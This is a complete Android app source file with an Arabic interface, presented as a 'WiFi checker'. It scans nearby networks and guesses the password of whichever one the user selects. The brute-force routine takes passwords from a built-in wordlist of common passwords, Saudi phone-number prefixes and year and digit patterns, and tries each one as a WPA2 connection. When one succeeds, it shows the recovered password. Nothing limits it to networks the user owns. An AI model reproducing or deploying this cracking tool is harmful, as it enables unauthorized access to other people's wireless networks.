package com.tyz.wifichk;

import android.Manifest;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkRequest;
import android.net.wifi.ScanResult;
import android.net.wifi.WifiConfiguration;
import android.net.wifi.WifiManager;
import android.net.wifi.WifiNetworkSpecifier;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.text.InputType;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.animation.AlphaAnimation;
import android.view.animation.Animation;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;

import java.util.ArrayList;
import java.util.Collections;
import java.util.List;

public class MainActivity extends android.app.Activity {

    private static final int PERM_REQ = 100;
    private static final int BG_DARK = 0xFF1A1A2E;
    private static final int BG_CARD = 0xFF16213E;
    private static final int BG_CARD_ALT = 0xFF1B3A4B;
    private static final int ACCENT = 0xFF00D4AA;
    private static final int TEXT_PRIMARY = 0xFFEEEEEE;
    private static final int TEXT_DIM = 0xFF888888;
    private static final int RED = 0xFFFF4757;
    private static final int YELLOW = 0xFFFFD93D;
    private static final int ORANGE = 0xFFFF9F43;

    private WifiManager wifiManager;
    private ConnectivityManager connManager;
    private Handler handler = new Handler(Looper.getMainLooper());

    private LinearLayout networkListLayout;
    private EditText passwordInput;
    private TextView statusText;
    private TextView bruteStatusText;
    private TextView bruteProgressText;
    private ProgressBar bruteProgressBar;
    private View checkButton;
    private TextView checkButtonText;
    private View bruteButton;
    private TextView bruteButtonText;
    private View stopButton;
    private ProgressBar progressBar;
    private TextView selectedNetworkText;
    private LinearLayout brutePanel;
    private String selectedSSID = null;
    private String selectedBSSID = null;

    private ConnectivityManager.NetworkCallback activeCallback = null;
    private volatile boolean bruteRunning = false;
    private volatile boolean bruteStop = false;

    // ─── WORDLIST ──────────────────────────────────────────────
    private List<String> buildWordlist() {
        List<String> list = new ArrayList<>();

        // common passwords
        String[] common = {
            "12345678", "123456789", "1234567890", "00000000", "000000000",
            "11111111", "22222222", "33333333", "44444444", "55555555",
            "66666666", "77777777", "88888888", "99999999",
            "11223344", "12341234", "12121212", "13131313", "14141414",
            "87654321", "987654321", "9876543210", "0123456789",
            "11112222", "11111112", "99999991",
            "password", "password1", "Password1", "password123",
            "abcdefgh", "abcd1234", "abc12345", "qwerty123", "qwertyui",
            "iloveyou", "trustno1", "sunshine", "princess", "football",
            "aa123456", "asd123456", "zxcvbnm1",
            "wifi1234", "wifi12345", "wifipass", "internet",
            "homewifi", "mywifi123", "admin123", "admin1234",
            "1q2w3e4r", "1qaz2wsx", "q1w2e3r4",
            // Arabic common
            "bismillah", "alhamdulillah", "inshallah",
            "mohammed", "muhammad", "ahmad1234",
        };
        for (String s : common) list.add(s);

        // 8-digit numeric patterns: 05XXXXXXX Saudi phone prefixes
        String[] prefixes = {"050", "053", "054", "055", "056", "057", "058", "059"};
        for (String p : prefixes) {
            // common endings
            list.add(p + "00000");
            list.add(p + "11111");
            list.add(p + "12345");
            list.add(p + "123456");
            list.add(p + "000000");
            list.add(p + "111111");
            list.add(p + "999999");
        }

        // repeating 8-digit
        for (int d = 0; d <= 9; d++) {
            String s = "";
            for (int i = 0; i < 8; i++) s += d;
            if (!list.contains(s)) list.add(s);
            String s9 = s + d;
            if (!list.contains(s9)) list.add(s9);
            String s10 = s9 + d;
            if (!list.contains(s10)) list.add(s10);
        }

        // sequential patterns
        for (int start = 0; start <= 2; start++) {
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < 8; i++) sb.append((start + i) % 10);
            String s = sb.toString();
            if (!list.contains(s)) list.add(s);
        }

        // year-based: 2020xxxx, 2021xxxx, 2022xxxx, 2023xxxx, 2024xxxx
        for (int y = 2015; y <= 2026; y++) {
            list.add(y + "0000");
            list.add(y + "1234");
            list.add(y + "2024");
            list.add(y + "2025");
            list.add(y + "" + y);
        }

        // double patterns
        list.add("abcdabcd");
        list.add("1234abcd");
        list.add("abcd5678");
        list.add("test1234");
        list.add("pass1234");
        list.add("passw0rd");
        list.add("changeme");
        list.add("welcome1");
        list.add("letmein1");

        // remove duplicates and < 8 chars
        List<String> clean = new ArrayList<>();
        java.util.Set<String> seen = new java.util.HashSet<>();
        for (String s : list) {
            if (s.length() >= 8 && seen.add(s)) clean.add(s);
        }
        return clean;
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        wifiManager = (WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
        connManager = (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);
        buildUI();
        requestPerms();
    }

    private void requestPerms() {
        List<String> perms = new ArrayList<>();
        perms.add(Manifest.permission.ACCESS_FINE_LOCATION);
        perms.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        if (Build.VERSION.SDK_INT >= 33) {
            perms.add(Manifest.permission.NEARBY_WIFI_DEVICES);
        }
        boolean needRequest = false;
        for (String p : perms) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) {
                needRequest = true;
                break;
            }
        }
        if (needRequest) {
            requestPermissions(perms.toArray(new String[0]), PERM_REQ);
        } else {
            startScan();
        }
    }

    @Override
    public void onRequestPermissionsResult(int req, String[] perms, int[] results) {
        if (req == PERM_REQ) {
            boolean granted = true;
            for (int r : results) {
                if (r != PackageManager.PERMISSION_GRANTED) { granted = false; break; }
            }
            if (granted) {
                startScan();
            } else {
                statusText.setText("⚠ نحتاج صلاحية الموقع لمسح الشبكات");
                statusText.setTextColor(YELLOW);
            }
        }
    }

    // ─── UI ────────────────────────────────────────────────────

    private void buildUI() {
        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(BG_DARK);
        scroll.setFillViewport(true);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        int pad = dp(20);
        root.setPadding(pad, dp(44), pad, pad);

        // title
        TextView title = new TextView(this);
        title.setText("فاحص WiFi");
        title.setTextSize(TypedValue.COMPLEX_UNIT_SP, 26);
        title.setTextColor(TEXT_PRIMARY);
        title.setTypeface(Typeface.DEFAULT_BOLD);
        title.setGravity(Gravity.CENTER);
        root.addView(title, matchWrap());

        // subtitle
        TextView sub = new TextView(this);
        sub.setText("فحص يدوي أو تلقائي لكلمات المرور");
        sub.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13);
        sub.setTextColor(TEXT_DIM);
        sub.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams subLp = matchWrap();
        subLp.topMargin = dp(2);
        subLp.bottomMargin = dp(16);
        root.addView(sub, subLp);

        // ── selected network ──
        selectedNetworkText = new TextView(this);
        selectedNetworkText.setText("اختر شبكة من القائمة ▼");
        selectedNetworkText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        selectedNetworkText.setTextColor(TEXT_DIM);
        selectedNetworkText.setGravity(Gravity.CENTER);
        selectedNetworkText.setPadding(dp(14), dp(12), dp(14), dp(12));
        selectedNetworkText.setBackground(makeRoundRect(BG_CARD, dp(10)));
        LinearLayout.LayoutParams selLp = matchWrap();
        selLp.bottomMargin = dp(10);
        root.addView(selectedNetworkText, selLp);

        // ── password input ──
        passwordInput = new EditText(this);
        passwordInput.setHint("كلمة المرور (للفحص اليدوي)");
        passwordInput.setHintTextColor(0xFF555555);
        passwordInput.setTextColor(TEXT_PRIMARY);
        passwordInput.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        passwordInput.setInputType(InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_VARIATION_PASSWORD);
        passwordInput.setPadding(dp(14), dp(12), dp(14), dp(12));
        passwordInput.setBackground(makeRoundRect(BG_CARD, dp(10)));
        passwordInput.setGravity(Gravity.RIGHT);
        LinearLayout.LayoutParams passLp = matchWrap();
        passLp.bottomMargin = dp(10);
        root.addView(passwordInput, passLp);

        // ── buttons row ──
        LinearLayout btnRow = new LinearLayout(this);
        btnRow.setOrientation(LinearLayout.HORIZONTAL);
        btnRow.setGravity(Gravity.CENTER);

        // manual check button
        FrameLayout checkFrame = new FrameLayout(this);
        checkFrame.setBackground(makeRoundRect(ACCENT, dp(10)));
        checkFrame.setPadding(0, dp(12), 0, dp(12));
        checkFrame.setClickable(true);
        checkButton = checkFrame;

        checkButtonText = new TextView(this);
        checkButtonText.setText("فحص يدوي ✓");
        checkButtonText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        checkButtonText.setTextColor(0xFF0F0F1A);
        checkButtonText.setTypeface(Typeface.DEFAULT_BOLD);
        checkButtonText.setGravity(Gravity.CENTER);
        checkFrame.addView(checkButtonText, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT, Gravity.CENTER));

        progressBar = new ProgressBar(this);
        progressBar.setVisibility(View.GONE);
        checkFrame.addView(progressBar, new FrameLayout.LayoutParams(dp(24), dp(24), Gravity.CENTER));

        checkFrame.setOnClickListener(v -> onCheckClicked());
        LinearLayout.LayoutParams checkLp = lp(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        checkLp.rightMargin = dp(6);
        btnRow.addView(checkFrame, checkLp);

        // brute button
        FrameLayout bruteFrame = new FrameLayout(this);
        bruteFrame.setBackground(makeRoundRect(ORANGE, dp(10)));
        bruteFrame.setPadding(0, dp(12), 0, dp(12));
        bruteFrame.setClickable(true);
        bruteButton = bruteFrame;

        bruteButtonText = new TextView(this);
        bruteButtonText.setText("فحص تلقائي ⚡");
        bruteButtonText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        bruteButtonText.setTextColor(0xFF0F0F1A);
        bruteButtonText.setTypeface(Typeface.DEFAULT_BOLD);
        bruteButtonText.setGravity(Gravity.CENTER);
        bruteFrame.addView(bruteButtonText, new FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT, Gravity.CENTER));

        bruteFrame.setOnClickListener(v -> onBruteClicked());
        LinearLayout.LayoutParams bruteLp = lp(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        bruteLp.leftMargin = dp(6);
        btnRow.addView(bruteFrame, bruteLp);

        LinearLayout.LayoutParams rowLp = matchWrap();
        rowLp.bottomMargin = dp(10);
        root.addView(btnRow, rowLp);

        // ── brute-force panel (hidden by default) ──
        brutePanel = new LinearLayout(this);
        brutePanel.setOrientation(LinearLayout.VERTICAL);
        brutePanel.setBackground(makeRoundRect(BG_CARD, dp(10)));
        brutePanel.setPadding(dp(14), dp(12), dp(14), dp(12));
        brutePanel.setVisibility(View.GONE);

        bruteStatusText = new TextView(this);
        bruteStatusText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        bruteStatusText.setTextColor(ORANGE);
        bruteStatusText.setGravity(Gravity.CENTER);
        brutePanel.addView(bruteStatusText, matchWrap());

        bruteProgressText = new TextView(this);
        bruteProgressText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        bruteProgressText.setTextColor(TEXT_DIM);
        bruteProgressText.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams bptLp = matchWrap();
        bptLp.topMargin = dp(4);
        brutePanel.addView(bruteProgressText, bptLp);

        bruteProgressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        bruteProgressBar.setMax(100);
        bruteProgressBar.setProgress(0);
        LinearLayout.LayoutParams barLp = matchWrap();
        barLp.topMargin = dp(8);
        brutePanel.addView(bruteProgressBar, barLp);

        // stop button
        TextView stopBtn = new TextView(this);
        stopBtn.setText("⏹  إيقاف");
        stopBtn.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        stopBtn.setTextColor(RED);
        stopBtn.setGravity(Gravity.CENTER);
        stopBtn.setPadding(0, dp(10), 0, dp(4));
        stopBtn.setClickable(true);
        stopBtn.setOnClickListener(v -> {
            bruteStop = true;
            bruteStatusText.setText("جاري الإيقاف...");
        });
        stopButton = stopBtn;
        brutePanel.addView(stopBtn, matchWrap());

        LinearLayout.LayoutParams panelLp = matchWrap();
        panelLp.bottomMargin = dp(10);
        root.addView(brutePanel, panelLp);

        // ── status ──
        statusText = new TextView(this);
        statusText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        statusText.setTextColor(TEXT_DIM);
        statusText.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams stLp = matchWrap();
        stLp.bottomMargin = dp(14);
        root.addView(statusText, stLp);

        // ── scan button ──
        TextView scanBtn = new TextView(this);
        scanBtn.setText("🔄  مسح الشبكات");
        scanBtn.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13);
        scanBtn.setTextColor(ACCENT);
        scanBtn.setGravity(Gravity.CENTER);
        scanBtn.setPadding(0, dp(6), 0, dp(10));
        scanBtn.setClickable(true);
        scanBtn.setOnClickListener(v -> startScan());
        root.addView(scanBtn, matchWrap());

        // ── network list header ──
        TextView listHeader = new TextView(this);
        listHeader.setText("الشبكات المتاحة");
        listHeader.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        listHeader.setTextColor(TEXT_DIM);
        LinearLayout.LayoutParams hdrLp = matchWrap();
        hdrLp.bottomMargin = dp(6);
        root.addView(listHeader, hdrLp);

        // ── network list ──
        networkListLayout = new LinearLayout(this);
        networkListLayout.setOrientation(LinearLayout.VERTICAL);
        root.addView(networkListLayout, matchWrap());

        // ── credit ──
        TextView credit = new TextView(this);
        credit.setText("@4.tyz");
        credit.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        credit.setTextColor(0xFF444444);
        credit.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams credLp = matchWrap();
        credLp.topMargin = dp(20);
        root.addView(credit, credLp);

        scroll.addView(root, new ScrollView.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));
        setContentView(scroll);
    }

    // ─── SCAN ──────────────────────────────────────────────────

    private void startScan() {
        if (!wifiManager.isWifiEnabled()) {
            statusText.setText("⚠ شغّل الواي فاي أولاً");
            statusText.setTextColor(YELLOW);
            return;
        }
        statusText.setText("جاري المسح...");
        statusText.setTextColor(TEXT_DIM);

        registerReceiver(new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                try { unregisterReceiver(this); } catch (Exception ignored) {}
                displayResults();
            }
        }, new IntentFilter(WifiManager.SCAN_RESULTS_AVAILABLE_ACTION));

        boolean started = wifiManager.startScan();
        if (!started) {
            handler.postDelayed(this::displayResults, 500);
        }
    }

    private void displayResults() {
        List<ScanResult> results;
        try {
            results = wifiManager.getScanResults();
        } catch (SecurityException e) {
            statusText.setText("⚠ ما عندنا صلاحية");
            statusText.setTextColor(RED);
            return;
        }

        java.util.Map<String, ScanResult> best = new java.util.LinkedHashMap<>();
        for (ScanResult r : results) {
            String ssid = r.SSID;
            if (ssid == null || ssid.isEmpty()) continue;
            ScanResult existing = best.get(ssid);
            if (existing == null || r.level > existing.level) {
                best.put(ssid, r);
            }
        }
        List<ScanResult> filtered = new ArrayList<>(best.values());
        Collections.sort(filtered, (a, b) -> b.level - a.level);

        networkListLayout.removeAllViews();

        if (filtered.isEmpty()) {
            statusText.setText("ما لقيت شبكات — جرب ثاني");
            statusText.setTextColor(TEXT_DIM);
            return;
        }

        statusText.setText(filtered.size() + " شبكة");
        statusText.setTextColor(ACCENT);

        for (ScanResult r : filtered) {
            addNetworkItem(r);
        }
    }

    private void addNetworkItem(ScanResult result) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setPadding(dp(12), dp(10), dp(12), dp(10));

        boolean isSelected = result.SSID.equals(selectedSSID);
        row.setBackground(makeRoundRect(isSelected ? BG_CARD_ALT : BG_CARD, dp(8)));
        row.setClickable(true);

        // signal strength bar
        int bars = WifiManager.calculateSignalLevel(result.level, 5);
        TextView signal = new TextView(this);
        String barStr = "";
        for (int i = 0; i < 4; i++) barStr += (i < bars) ? "▰" : "▱";
        signal.setText(barStr);
        signal.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        signal.setTextColor(bars >= 3 ? ACCENT : bars >= 2 ? YELLOW : RED);
        LinearLayout.LayoutParams sigLp = lp(ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        sigLp.rightMargin = dp(10);
        row.addView(signal, sigLp);

        // info
        LinearLayout info = new LinearLayout(this);
        info.setOrientation(LinearLayout.VERTICAL);

        TextView name = new TextView(this);
        name.setText(result.SSID);
        name.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        name.setTextColor(isSelected ? ACCENT : TEXT_PRIMARY);
        name.setTypeface(Typeface.DEFAULT_BOLD);
        info.addView(name);

        TextView detail = new TextView(this);
        detail.setText(getSecurityType(result) + "  •  " + result.level + " dBm");
        detail.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        detail.setTextColor(TEXT_DIM);
        info.addView(detail);

        row.addView(info, lp(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        if (isSelected) {
            TextView check = new TextView(this);
            check.setText("✓");
            check.setTextSize(TypedValue.COMPLEX_UNIT_SP, 18);
            check.setTextColor(ACCENT);
            row.addView(check);
        }

        row.setOnClickListener(v -> {
            selectedSSID = result.SSID;
            selectedBSSID = result.BSSID;
            selectedNetworkText.setText("🔗  " + result.SSID);
            selectedNetworkText.setTextColor(ACCENT);
            displayResults();
        });

        LinearLayout.LayoutParams rowLp = matchWrap();
        rowLp.bottomMargin = dp(5);
        networkListLayout.addView(row, rowLp);
    }

    private String getSecurityType(ScanResult result) {
        String caps = result.capabilities;
        if (caps.contains("WPA3")) return "WPA3";
        if (caps.contains("WPA2")) return "WPA2";
        if (caps.contains("WPA")) return "WPA";
        if (caps.contains("WEP")) return "WEP";
        return "مفتوحة";
    }

    // ─── MANUAL CHECK ──────────────────────────────────────────

    private void onCheckClicked() {
        if (bruteRunning) return;
        if (selectedSSID == null) {
            statusText.setText("⚠ اختر شبكة أولاً");
            statusText.setTextColor(YELLOW);
            shake(checkButton);
            return;
        }
        String pass = passwordInput.getText().toString();
        if (pass.isEmpty()) {
            statusText.setText("⚠ ادخل كلمة المرور");
            statusText.setTextColor(YELLOW);
            shake(passwordInput);
            return;
        }
        if (pass.length() < 8) {
            statusText.setText("✖ أقل من 8 حروف — خطأ");
            statusText.setTextColor(RED);
            return;
        }

        setManualLoading(true);
        statusText.setText("جاري الفحص...");
        statusText.setTextColor(TEXT_DIM);

        tryPassword(selectedSSID, pass, (success) -> {
            setManualLoading(false);
            showResult(success, selectedSSID, pass);
        });
    }

    // ─── BRUTE-FORCE ───────────────────────────────────────────

    private void onBruteClicked() {
        if (bruteRunning) return;
        if (selectedSSID == null) {
            statusText.setText("⚠ اختر شبكة أولاً");
            statusText.setTextColor(YELLOW);
            shake(bruteButton);
            return;
        }

        List<String> wordlist = buildWordlist();
        bruteRunning = true;
        bruteStop = false;
        brutePanel.setVisibility(View.VISIBLE);
        bruteButton.setEnabled(false);
        bruteButton.setAlpha(0.5f);
        checkButton.setEnabled(false);
        checkButton.setAlpha(0.5f);
        bruteProgressBar.setMax(wordlist.size());
        bruteProgressBar.setProgress(0);
        bruteStatusText.setText("⚡ بدأ الفحص التلقائي — " + wordlist.size() + " كلمة");
        bruteStatusText.setTextColor(ORANGE);
        bruteProgressText.setText("0 / " + wordlist.size());
        statusText.setText("");

        runBruteSequence(selectedSSID, wordlist, 0);
    }

    private void runBruteSequence(String ssid, List<String> wordlist, int index) {
        if (bruteStop || index >= wordlist.size()) {
            handler.post(() -> {
                bruteRunning = false;
                bruteButton.setEnabled(true);
                bruteButton.setAlpha(1f);
                checkButton.setEnabled(true);
                checkButton.setAlpha(1f);
                if (bruteStop) {
                    bruteStatusText.setText("⏹ تم الإيقاف عند " + index + " / " + wordlist.size());
                    bruteStatusText.setTextColor(YELLOW);
                } else {
                    bruteStatusText.setText("✖ انتهى — ما لقى كلمة مرور صحيحة");
                    bruteStatusText.setTextColor(RED);
                }
            });
            return;
        }

        String pass = wordlist.get(index);
        handler.post(() -> {
            bruteProgressBar.setProgress(index + 1);
            bruteProgressText.setText((index + 1) + " / " + wordlist.size() + "  —  جاري: " + pass);
        });

        tryPassword(ssid, pass, (success) -> {
            if (success) {
                handler.post(() -> {
                    bruteRunning = false;
                    bruteButton.setEnabled(true);
                    bruteButton.setAlpha(1f);
                    checkButton.setEnabled(true);
                    checkButton.setAlpha(1f);
                    bruteStatusText.setText("✔ وجدها! كلمة المرور:");
                    bruteStatusText.setTextColor(ACCENT);
                    bruteProgressText.setText("🔑  " + pass);
                    bruteProgressText.setTextColor(ACCENT);
                    bruteProgressText.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16);
                    bruteProgressText.setTypeface(Typeface.DEFAULT_BOLD);
                    statusText.setText("✔ " + ssid + " — " + pass);
                    statusText.setTextColor(ACCENT);
                    pulseView(brutePanel);
                    // put found password in input field
                    passwordInput.setText(pass);
                });
            } else {
                // next password
                runBruteSequence(ssid, wordlist, index + 1);
            }
        });
    }

    // ─── CONNECTION TEST ENGINE ────────────────────────────────

    private interface PasswordCallback {
        void onResult(boolean success);
    }

    private void tryPassword(String ssid, String password, PasswordCallback callback) {
        if (Build.VERSION.SDK_INT >= 29) {
            tryModern(ssid, password, callback);
        } else {
            tryLegacy(ssid, password, callback);
        }
    }

    private void tryModern(String ssid, String password, PasswordCallback callback) {
        if (Build.VERSION.SDK_INT < 29) return;

        if (activeCallback != null) {
            try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception ignored) {}
            activeCallback = null;
        }

        WifiNetworkSpecifier specifier = new WifiNetworkSpecifier.Builder()
                .setSsid(ssid)
                .setWpa2Passphrase(password)
                .build();

        NetworkRequest request = new NetworkRequest.Builder()
                .addTransportType(NetworkCapabilities.TRANSPORT_WIFI)
                .setNetworkSpecifier(specifier)
                .build();

        final boolean[] responded = {false};

        activeCallback = new ConnectivityManager.NetworkCallback() {
            @Override
            public void onAvailable(Network network) {
                if (responded[0]) return;
                responded[0] = true;
                cleanup();
                callback.onResult(true);
            }

            @Override
            public void onUnavailable() {
                if (responded[0]) return;
                responded[0] = true;
                cleanup();
                callback.onResult(false);
            }

            private void cleanup() {
                try { connManager.unregisterNetworkCallback(this); } catch (Exception ignored) {}
                activeCallback = null;
            }
        };

        try {
            connManager.requestNetwork(request, activeCallback);
        } catch (Exception e) {
            callback.onResult(false);
            return;
        }

        // timeout 12s
        handler.postDelayed(() -> {
            if (!responded[0]) {
                responded[0] = true;
                try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception ignored) {}
                activeCallback = null;
                callback.onResult(false);
            }
        }, 12000);
    }

    @SuppressWarnings("deprecation")
    private void tryLegacy(String ssid, String password, PasswordCallback callback) {
        WifiConfiguration config = new WifiConfiguration();
        config.SSID = "\"" + ssid + "\"";
        config.preSharedKey = "\"" + password + "\"";
        config.allowedKeyManagement.set(WifiConfiguration.KeyMgmt.WPA_PSK);

        int netId = wifiManager.addNetwork(config);
        if (netId == -1) {
            callback.onResult(false);
            return;
        }

        wifiManager.disconnect();
        boolean enabled = wifiManager.enableNetwork(netId, true);
        if (!enabled) {
            wifiManager.removeNetwork(netId);
            callback.onResult(false);
            return;
        }

        handler.postDelayed(() -> {
            android.net.wifi.WifiInfo info = wifiManager.getConnectionInfo();
            boolean connected = info != null
                    && info.getSSID() != null
                    && info.getSSID().replace("\"", "").equals(ssid)
                    && info.getNetworkId() != -1;

            wifiManager.removeNetwork(netId);
            wifiManager.reconnect();
            callback.onResult(connected);
        }, 5000);
    }

    // ─── RESULT ────────────────────────────────────────────────

    private void showResult(boolean correct, String ssid, String pass) {
        if (correct) {
            statusText.setText("✔ صحيحة — " + ssid);
            statusText.setTextColor(ACCENT);
            pulseView(statusText);
        } else {
            statusText.setText("✖ خاطئة — " + ssid);
            statusText.setTextColor(RED);
            shake(statusText);
        }
    }

    // ─── HELPERS ───────────────────────────────────────────────

    private void setManualLoading(boolean loading) {
        if (loading) {
            checkButtonText.setVisibility(View.INVISIBLE);
            progressBar.setVisibility(View.VISIBLE);
            checkButton.setEnabled(false);
            checkButton.setAlpha(0.6f);
        } else {
            checkButtonText.setVisibility(View.VISIBLE);
            progressBar.setVisibility(View.GONE);
            checkButton.setEnabled(true);
            checkButton.setAlpha(1f);
        }
    }

    private void shake(View v) {
        android.view.animation.TranslateAnimation anim =
                new android.view.animation.TranslateAnimation(-dp(8), dp(8), 0, 0);
        anim.setDuration(80);
        anim.setRepeatCount(3);
        anim.setRepeatMode(Animation.REVERSE);
        v.startAnimation(anim);
    }

    private void pulseView(View v) {
        AlphaAnimation pulse = new AlphaAnimation(0.3f, 1f);
        pulse.setDuration(400);
        pulse.setRepeatCount(1);
        pulse.setRepeatMode(Animation.REVERSE);
        v.startAnimation(pulse);
    }

    private GradientDrawable makeRoundRect(int color, int radius) {
        GradientDrawable d = new GradientDrawable();
        d.setShape(GradientDrawable.RECTANGLE);
        d.setColor(color);
        d.setCornerRadius(radius);
        return d;
    }

    private int dp(int v) {
        return (int) TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, getResources().getDisplayMetrics());
    }

    private LinearLayout.LayoutParams matchWrap() {
        return new LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
    }

    private LinearLayout.LayoutParams lp(int w, int h) {
        return new LinearLayout.LayoutParams(w, h);
    }

    private LinearLayout.LayoutParams lp(int w, int h, float weight) {
        return new LinearLayout.LayoutParams(w, h, weight);
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        bruteStop = true;
        if (activeCallback != null) {
            try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception ignored) {}
        }
    }
}
